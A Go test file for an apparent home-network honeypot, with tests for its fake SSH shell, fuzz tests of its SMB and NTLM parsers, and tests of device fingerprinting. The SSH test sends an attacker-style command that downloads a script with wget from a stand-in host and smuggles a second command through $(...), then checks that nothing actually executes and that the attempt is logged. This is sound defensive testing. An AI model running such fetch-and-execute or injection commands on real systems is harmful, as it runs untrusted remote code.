package main

import (
	"bytes"
	"encoding/binary"
	"log/slog"
	"math/rand/v2"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"
)

func TestFakeComputer(t *testing.T) {
	key, err := hostKey(filepath.Join(t.TempDir(), "key"))
	if err != nil {
		t.Fatal(err)
	}
	logPath := filepath.Join(t.TempDir(), "log")
	f, _ := openLog(logPath, maxLog)
	l, in := slog.New(slog.NewJSONHandler(f, nil)), &lure{}
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	defer ln.Close()
	go serve(ln, "SSH", l, newAlerter(l), sshTrap(newConfig(key, l, in), in))
	dial := func() (*ssh.Client, error) {
		return ssh.Dial("tcp", ln.Addr().String(), &ssh.ClientConfig{User: "root", Auth: []ssh.AuthMethod{ssh.Password("x")}, HostKeyCallback: ssh.InsecureIgnoreHostKey()})
	}
	for i := 1; i < letInEvery; i++ {
		if _, err := dial(); err == nil {
			t.Fatal("let in too early")
		}
	}
	c, err := dial()
	if err != nil {
		t.Fatal(err)
	}
	canary := filepath.Join(t.TempDir(), "canary")
	if _, err := c.Dial("tcp", "192.0.2.77:25"); err == nil {
		t.Error("the trap can be used as a relay")
	}
	s, err := c.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	out, err := s.CombinedOutput("id; touch " + canary + " && wget http://evil.example/x.sh; $(touch " + canary + ")")
	if err != nil || !strings.HasPrefix(string(out), "uid=0(root)") {
		t.Errorf("%q %v", out, err)
	}
	c.Close()
	if _, err := os.Stat(canary); err == nil {
		t.Fatal("a command was really run")
	}
	var log []byte
	for range 100 {
		if log, _ = os.ReadFile(logPath); bytes.Contains(log, []byte(`"kind":"clues"`)) {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	for _, want := range []string{`wget http://evil.example/x.sh`, `"what":"tried to connect onwards to","text":"192.0.2.77:25"`, `gave this away`} {
		if !bytes.Contains(log, []byte(want)) {
			t.Errorf("missing %s in %s", want, log)
		}
	}
	in.mu.Lock()
	defer in.mu.Unlock()
	if in.inside != 0 {
		t.Error("a slot was not given back")
	}
}

// Whatever arrives from the network must not be able to crash the service.
func TestHostileInput(t *testing.T) {
	rnd := rand.New(rand.NewPCG(1, 2))
	al, _ := alerts()
	auth := append(make([]byte, 64), "NTLMSSP\x00\x03\x00\x00\x00"...)
	for i := range 3000 {
		b := make([]byte, rnd.IntN(300))
		for j := range b {
			b[j] = byte(rnd.IntN(256))
		}
		netbiosNames(b)
		ntlmNames(b)
		answer(string(b))
		if len(b) >= 36 {
			smbVersion(b)
		}
		if i%10 == 0 {
			m := append(append([]byte("\xfeSMB"), auth[4:]...), b...)
			m = append(m, make([]byte, 40)...)
			binary.LittleEndian.PutUint16(m[12:], uint16(i/10%3))
			us, them := net.Pipe()
			us.SetDeadline(time.Now().Add(time.Second))
			go func() {
				them.Write(append(binary.BigEndian.AppendUint32(nil, uint32(len(m))), m...))
				them.Close()
			}()
			smb(us, &visit{l: al.l})
		}
	}
}

func TestLook(t *testing.T) {
	elsewhere := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) { t.Error("a device sent the Pi to another address") }))
	defer elsewhere.Close()
	if _, _, err := fetch(strings.Replace(elsewhere.URL, "127.0.0.1", "localhost", 1), "127.0.0.1"); err == nil {
		t.Error("followed a name")
	}
	device := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Location", elsewhere.URL)
		w.Header().Set("Server", "cam/1.0")
		w.WriteHeader(302)
		w.Write([]byte("<title>IP Camera\n&amp; more</title>"))
	}))
	defer device.Close()
	p := profile{Info: webFacts(device.URL+"/", "127.0.0.1")}
	if len(p.Info) != 2 || guess(p, "00:00:5e:00:53:01", false) != "a security camera" {
		t.Error(p.Info)
	}
	for text, want := range map[string]string{"Open port 62078": "an iPhone or iPad", "_ipp._tcp": "a printer", "Espressif Inc.": "a smart home device", "xyz": ""} {
		if got := guess(profile{Info: []fact{{"x", text}, {"Sites", "printer.example"}}}, "00:00:5e:00:53:01", false); got != want {
			t.Errorf("%s: %q, want %q", text, got, want)
		}
	}
	if got := guess(profile{}, "02:00:5e:00:53:01", false); got != "a phone, tablet or laptop" {
		t.Error(got)
	}
}
